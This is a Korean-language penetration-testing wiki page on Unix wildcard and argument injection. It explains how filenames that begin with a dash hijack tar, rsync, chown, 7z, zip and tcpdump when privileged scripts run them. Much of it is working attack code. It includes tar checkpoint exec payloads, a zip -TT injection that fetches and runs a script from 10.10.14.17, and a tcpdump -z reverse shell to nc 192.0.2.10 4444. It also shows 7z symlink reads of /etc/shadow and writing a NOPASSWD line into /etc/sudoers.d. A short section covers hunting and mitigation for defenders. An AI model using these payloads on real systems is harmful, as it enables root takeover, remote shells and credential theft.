# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>와일드카드 악용 기법

{{#include ../../banners/hacktricks-training.md}}

> 와일드카드(일명 *글로브*) **인수 주입**은 권한이 높은 스크립트가 `tar`, `chown`, `rsync`, `zip`, `7z` 같은 Unix 바이너리를 인용되지 않은 와일드카드 `*`와 함께 실행할 때 발생합니다.  
> 셸은 바이너리를 실행하기 **전에** 와일드카드를 확장하므로, 작업 디렉터리에 파일을 만들 수 있는 공격자는 `-`로 시작하는 파일 이름을 만들어, 해당 이름이 **데이터가 아닌 옵션으로** 해석되도록 할 수 있으며, 임의의 플래그나 명령까지 효과적으로 몰래 끼워 넣을 수 있습니다.<sup>[[6]](#references)</sup>
> 이 페이지에서는 유용한 원시 기법과 2026년까지의 최신 연구를 모았습니다.

권한 있는 작업을 찾는 방법은 [cron 및 systemd 타이머](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md)를 참조하세요. 데몬별 rsync 노출 정보는 [rsync 침투 테스트](../../network-services-pentesting/873-pentesting-rsync.md)를 참조하세요.

## chown / chmod

와일드카드가 확장될 때 옵션처럼 보이는 파일 이름을 악용해 `--reference` 플래그를 사용하면 **참조 파일에서 소유자/그룹 또는 권한 비트를 복사**할 수 있습니다.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

이후 root가 다음과 같은 명령을 실행하면:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

확장된 `--reference=.drf.php`가 지정된 소유자/모드를 덮어써, 대상 파일이 `.drf.php`의 메타데이터를 상속하게 됩니다(위와 같이 설정하면 공격자가 해당 파일에 쓸 수 있게 됩니다).<sup>[[6]](#references)</sup>

권한이 높은 헬퍼의 `chown` 행만이 아니라 전체를 검토하세요. 소유권이 변경되면 set-user-ID 또는 set-group-ID 비트가 지워질 수 있습니다. 권한이 높은 경우의 동작은 [POSIX에서 구현에 따라 정의되도록 두고 있습니다](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). 같은 작업에서 이후에 실행되는 `chmod`가 앞서 선택한 파일의 해당 비트를 복원하여 결과를 바꿀 수도 있습니다. 실행 가능한 권한 상승 경로로 판단하기 전에 실제 명령 순서, 쓰기 가능한 글롭 디렉터리, 영향을 받는 파일 및 링크 처리 방식, 결과 소유자와 모드, 마운트가 set-user-ID를 적용하는지 확인하세요. 헬퍼를 읽을 수 없다면 이 단계들은 알 수 없습니다.

*개념 증명 및 도구*: [`wildpwn`](https://github.com/localh0t/wildpwn)(결합 공격).<sup>[[7]](#references)</sup>
자세한 내용은 고전적인 DefenseCode 논문도 참고하세요.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>권한이 높은 스크립트에서의 GNU `cp`

권한이 낮은 사용자가 해당 디렉터리에 파일 이름을 만들 수 있는 경우, 호출자가 선택한 작업 디렉터리에서 단순 글롭을 사용해 복사하는 root 실행 스크립트를 검토하세요. 예: `cp .version * /etc/app/staged/`. GNU `cp`는 `*`에서 확장된 대시로 시작하는 파일 이름을 옵션으로 해석할 수 있습니다. `--preserve=mode` 옵션은 새 복사본에 원본 모드 비트를 유지할 수 있고, `--target-directory`는 복사 대상 위치를 바꿀 수 있습니다. 두 효과 모두 실제 스크립트 분기, 대상 위치의 상태, 유효 권한, 파일 시스템 정책, GNU `cp`의 동작을 확인해야 합니다. sudo 규칙이나 스크립트의 텍스트만으로 권한 상승이 입증되지는 않습니다. 피연산자 앞에 `./`를 붙이거나 `--`로 옵션 구문 분석을 끝내면 GNU `cp`에서 대시로 시작하는 이름이 옵션으로 해석되는 것을 방지할 수 있습니다([GNU Coreutils FAQ](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [`cp` 설명서](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

GNU tar의 **체크포인트** 기능과 체크포인트 동작을 악용해 임의의 명령을 실행합니다.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

root가 예를 들어 `tar -czf /root/backup.tgz *`를 실행하면 `shell.sh`가 root 권한으로 실행됩니다.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar / macOS 압축기 재정의 시 주의사항

최근 macOS의 기본 `tar`(`libarchive` 기반)는 GNU tar의 `--checkpoint` 인터페이스를 *제공하지 않지만* , bsdtar 문서에는 외부 압축기를 선택하는 **--use-compress-program** 옵션이 나와 있습니다.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
권한이 높은 스크립트가 `tar -cf backup.tar *`를 실행하면, 피해자의 `PATH`를 통해 `sh`가 선택되고 bsdtar는 이를 압축기로 실행합니다.<sup>[[11]](#references)</sup> 이는 옵션 삽입을 입증하지만, 그 자체만으로는 안정적으로 임의 명령을 실행할 수 있는 수단은 아닙니다. 와일드카드로 만들어진 파일명에는 `/`를 포함할 수 없고, bsdtar가 전달하는 것은 공격자가 선택한 셸 명령이 아니라 아카이브 데이터이기 때문입니다. 코드를 실행하려면 `PATH`를 통해 확인되는 제어 가능한 실행 파일이나, 유용한 프로그램을 지정할 수 있는 다른 인자 채널도 필요합니다.

---

## rsync

`rsync`에서는 `-e` 및 `--rsync-path`와 같은 명령줄 플래그로 원격 셸이나 원격 바이너리를 재정의할 수 있습니다.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

나중에 root가 `rsync -az * backup:/srv/`로 디렉터리를 보관하면, 삽입된 플래그가 원격 셸 메커니즘을 통해 셸을 실행할 수 있습니다.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (`rsync` 모드).

---

## 7-Zip / 7z / 7za

권한이 높은 스크립트가 와일드카드 앞에 `--`를 붙여 *방어적으로* 처리하더라도(옵션 파싱을 막기 위해), 7-Zip CLI는 파일명 앞에 `@`를 붙이는 **파일 목록 파일**을 지원합니다. 여기에 심볼릭 링크를 결합하면 *임의의 파일을 외부로 유출*할 수 있습니다.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

root가 다음과 같은 명령을 실행하면:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip은 `root.txt`(→ `/etc/shadow`)를 파일 목록으로 읽으려다 중단되며, **내용을 stderr에 출력합니다**.<sup>[[13]](#references)</sup>

7-Zip CLI는 일반 파일명과 `@listfiles`를 모두 위치 인자로 명시적으로 허용하므로, `@root.txt` 같은 문자 그대로의 파일명도 특별하게 처리됩니다. 따라서 이는 `-- *`를 사용해도 막히지 않습니다.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Info-ZIP `zip -T`에서의 아카이브 이름 삽입

권한이 있는 래퍼가 공격자가 지정한 이름의 아카이브를 `zip -T`로 **검사할 때**도 별도의 취약점이 발생합니다. 래퍼가 해당 이름을 따옴표로 묶인 하나의 인수로 전달하고 `*`를 확장하지 않더라도 마찬가지입니다. 영향을 받는 Unix용 Info-ZIP 빌드는 테스터를 호출하는 명령에 아카이브 경로명을 삽입합니다. 그러면 아카이브의 **파일 이름**에 있는 셸 메타문자는 아카이브 항목이나 삽입된 `-TT` 옵션이 아니라 래퍼의 권한으로 실행될 수 있습니다.<sup>[[19]](#references)[[20]](#references)</sup>

설치된 패키지의 패치 적용 여부를 확인하세요. Debian은 `zip` 3.0-16에서 이 문제를 수정했으며, 공급업체가 백포트한 버전은 다를 수 있습니다. 최초 보고에서 macOS `zip` 빌드는 영향을 받지 않았습니다.<sup>[[19]](#references)[[21]](#references)</sup>

영향을 받는 빌드에서 폐기 가능한 테스트 디렉터리를 사용하세요. 이 무해한 테스트는 셸 구문이 포함된 리터럴 파일 이름으로 아카이브를 만든 다음 `zip -T`로 검사합니다. 마커 파일은 테스터 명령이 셸에서 해석되었음을 보여 줍니다. 유효한 아카이브를 만드는 것 외에 아카이브 내용까지 제어할 **필요는 없습니다** .<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>옵션처럼 보이는 멤버 파일 이름

애플리케이션이 사용자 제어 파일 이름을 `zip`에 전달할 때(와일드카드를 사용하거나 `--` 없이 이름을 열거하는 방식) 사용할 수 있는 다른 실용적인 기본 기법이 두 가지 있습니다. 이러한 기법은 아카이브 경로가 아니라 *멤버*로 전달되는 인수를 제어해야 합니다.<sup>[[2]](#references)[[3]](#references)</sup>

- 테스트 훅을 통한 RCE: `-T`는 “아카이브 테스트”를 활성화하고 `-TT <cmd>` 테스터를 임의의 프로그램으로 바꿉니다(긴 형식: `--unzip-command <cmd>`). `-`로 시작하는 파일명을 삽입할 수 있다면, 짧은 옵션 파싱이 작동하도록 플래그를 서로 다른 파일명으로 나누세요.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

참고
- `'-T -TT <cmd>'`처럼 파일명 하나만 사용하지 마세요. 짧은 옵션은 문자 단위로 파싱되므로 실패합니다. 표시된 대로 토큰을 분리해 사용하세요.<sup>[[3]](#references)</sup>
- 애플리케이션이 파일명에서 슬래시를 제거한다면, 베어 호스트/IP에서 가져오고(기본 경로 `/index.html`) `-O`로 로컬에 저장한 다음 실행하세요.<sup>[[3]](#references)</sup>
- `-sc`(처리된 argv 표시) 또는 `-h2`(추가 도움말)로 파싱을 디버깅하면 토큰이 어떻게 처리되는지 파악할 수 있습니다.<sup>[[3]](#references)</sup>

예시(zip 3.0의 로컬 동작).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- 데이터 유출: 웹 계층이 `zip`의 stdout/stderr를 그대로 표시한다면(단순한 래퍼에서 흔함), `--help` 같은 삽입된 플래그나 잘못된 옵션으로 인한 오류가 HTTP 응답에 나타납니다. 이를 통해 명령줄 삽입을 확인하고 페이로드를 조정할 수 있습니다.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>추가 옵션 주입 후보

권한이 높은 래퍼가 와일드카드로 쓰기 가능한 디렉터리를 확장하는 경우, 문서화된 다음 옵션 후크를 확인해 볼 만합니다.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| 바이너리 | 악용할 플래그 | 효과 |
| --- | --- | --- |
| `flock` | `-c <cmd>` | 셸에 명령 문자열 전달 |
| `git`   | `-c core.sshCommand=<cmd>` | Git 가져오기/푸시에 SSH 대신 `<cmd>` 사용 |
| `scp`   | `-S <program>` | SSH 호환 대체 연결 프로그램 사용 |

이러한 기본 기능은 *tar/rsync/zip*의 고전적인 사례 외에도 유용하게 점검할 수 있습니다.

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>취약한 래퍼와 작업 찾기

최근 사례 연구와 탐지 지침에 따르면 와일드카드/argv 주입은 더 이상 **cron + tar** 문제에만 국한되지 않습니다.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> 같은 유형의 버그가 계속해서 다음과 같은 곳에서 발견됩니다:

- 공격자가 제어하는 업로드 디렉터리에서 "모든 항목을 zip/tar로 다운로드"하는 웹 기능
- 공격자가 제어하는 파일 이름/필터 필드를 가진 **tcpdump** 래퍼를 노출하는 공급업체/어플라이언스 디버그 셸
- 쓰기 가능한 디렉터리에서 `tar`, `rsync`, `7z`, `zip`, `chown` 또는 `chmod`를 호출하는 백업 또는 순환 작업

유용한 초기 분류 명령(`pspy` 호출에는 문서화된 프로세스/파일 이벤트 및 간격 플래그가 사용됩니다).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

빠른 휴리스틱:

- `-- *`는 여러 GNU 도구에 좋은 해결책이지만, `7z`/`7za`에는 **적용되지 않습니다** . `@listfiles`는 별도로 파싱되기 때문입니다.<sup>[[13]](#references)</sup>
- `zip`의 경우 사용자 제어 파일 이름을 직접 열거하는 래퍼를 살펴보세요. 셸 와일드카드 확장이 없어도 짧은 옵션 분리(`-T` + `-TT <cmd>`)는 여전히 작동합니다.<sup>[[2]](#references)[[3]](#references)</sup>
- `tcpdump`의 경우 **출력 파일 이름**, **순환 설정** 또는 **캡처 파일 재생** 인수를 제어할 수 있는 래퍼를 특히 주의 깊게 살펴보세요.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump 순환 후크(-G/-W/-z): 래퍼의 argv 주입을 통한 RCE

제한된 셸이나 공급업체 래퍼가 "파일 이름" 매개변수 등의 사용자 제어 필드를 엄격한 따옴표 처리나 검증 없이 이어 붙여 `tcpdump` 명령줄을 구성하면, 추가 `tcpdump` 플래그를 몰래 끼워 넣을 수 있습니다. `-G`(시간 기반 순환), `-W`(파일 수 제한), `-z <cmd>`(순환 후 실행 명령)를 조합하면 tcpdump를 실행하는 사용자(어플라이언스에서는 흔히 root) 권한으로 임의의 명령을 실행할 수 있습니다.<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- `tcpdump`에 전달되는 `argv`를 조작할 수 있습니다(예: `/debug/tcpdump --filter=... --file-name=<HERE>`와 같은 래퍼를 통해).<sup>[[4]](#references)[[18]](#references)</sup>
- 래퍼는 파일 이름 필드의 공백이나 `-`로 시작하는 토큰을 정제하지 않습니다.<sup>[[4]](#references)</sup>

클래식 PoC(쓰기 가능한 경로에서 리버스 셸 스크립트를 실행).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1`은 매초 순환하고, `-W 1`은 순환된 파일 하나만 만든 뒤 중지합니다. 순환 전에 캡처에 일치하는 패킷이 들어와야 합니다.<sup>[[18]](#references)</sup>
- `-z <cmd>`는 순환할 때마다 사후 순환 명령을 한 번 실행하고 닫힌 저장 파일 경로를 인수로 전달합니다. 스크립트/인터프리터의 인수 처리가 페이로드와 일치하는지 확인하세요.<sup>[[18]](#references)</sup>

이동식 미디어가 필요 없는 변형:

- 파일을 쓰는 다른 원시 기능(예: 출력을 리디렉션할 수 있는 별도의 명령 래퍼)이 있다면, 알려진 경로에 스크립트를 저장하고 `-z /path/script.sh`를 실행하세요. 필요한 경우 스크립트가 직접 `/bin/sh`를 호출하도록 하세요.<sup>[[18]](#references)</sup>
- 공급업체 래퍼에서 순환 후 경로를 지정할 수 있는 경우, 저장 파일 인수를 해석하는 사후 순환 명령과 함께 경로 제어 기능을 점검하세요. 경로 제어만으로는 파일 내용이 실행되지 않습니다.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: 와일드카드/추가 인수가 포함된 tcpdump → 임의 쓰기/읽기 및 루트 권한

sudoers 규칙의 잘못된 예:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

이 규칙에서는 tcpdump의 문서화된 파서에서 사용할 수 있는 여러 옵션이 허용됩니다.<sup>[[3]](#references)[[18]](#references)</sup>
- `*` 글로브와 느슨한 패턴은 첫 번째 `-w` 인수만 제한합니다. `tcpdump`는 여러 `-w` 옵션을 허용하며, 마지막 옵션이 적용됩니다.<sup>[[3]](#references)[[18]](#references)</sup>
- 이 규칙은 다른 옵션을 고정하지 않으므로 `-Z`, `-r`, `-V` 등을 사용할 수 있습니다.<sup>[[3]](#references)[[18]](#references)</sup>

관련 원시 기능은 아래에 설명되어 있습니다.<sup>[[3]](#references)[[18]](#references)</sup>
- 두 번째 `-w`로 대상 경로를 재정의합니다(첫 번째는 sudoers 조건만 충족).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- 첫 번째 `-w`에 경로 순회를 포함해 제한된 트리에서 벗어납니다.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-Z root`로 출력 파일의 소유자를 강제로 지정합니다(어디서든 루트 소유 파일을 생성).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-r`을 통해 조작된 캡처 파일을 재생하여 PCAP 형식으로 구조화된 쓰기를 수행합니다. `-w` 출력에는 바이너리 PCAP 헤더가 포함되므로, **일반적인 임의 바이트를 정확히 쓰는 방법은 아닙니다** . sudoers와 같은 텍스트 소비자는 헤더를 잘못된 구문으로 거부하더라도 뒤에 오는 페이로드 행을 받아들일 수 있습니다. 이 쓰기에 의존하기 전에 해당 소비자의 동작을 확인하세요.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>sudoers 행이 포함된 PCAP 재생</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- `-V <file>`로 임의 파일을 읽거나 비밀 정보를 유출합니다(저장 파일 목록을 해석). 오류 진단 메시지에 행이 표시되는 경우가 많아 내용이 유출됩니다.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB 덤프: Zip 인수 삽입을 통한 RCE + tcpdump sudo 설정 오류를 이용한 권한 상승](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - 전체 익스플로잇 체인](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - 와일드카드 삽입을 통한 셸 실행 가능성 탐지됨](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [미래로 돌아가다: 유닉스 와일드카드의 폭주(DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [GNU Coreutils `chown` 호출](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [GNU Coreutils `chmod` 호출](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [GNU tar 체크포인트](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [bsdtar(1) 매뉴얼](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [rsync(1) 매뉴얼](https://download.samba.org/pub/rsync/rsync.1)
- [13] [7-Zip 명령줄 구문](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [flock(1) 매뉴얼](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [OpenBSD `scp` 매뉴얼](https://man.openbsd.org/scp)
- [18] [tcpdump(8) 매뉴얼](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Info-ZIP 테스트 옵션 명령 삽입](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Info-ZIP 테스트 옵션 명령 삽입 공개](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Info-ZIP 명령어 삽입 취약점 수정](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
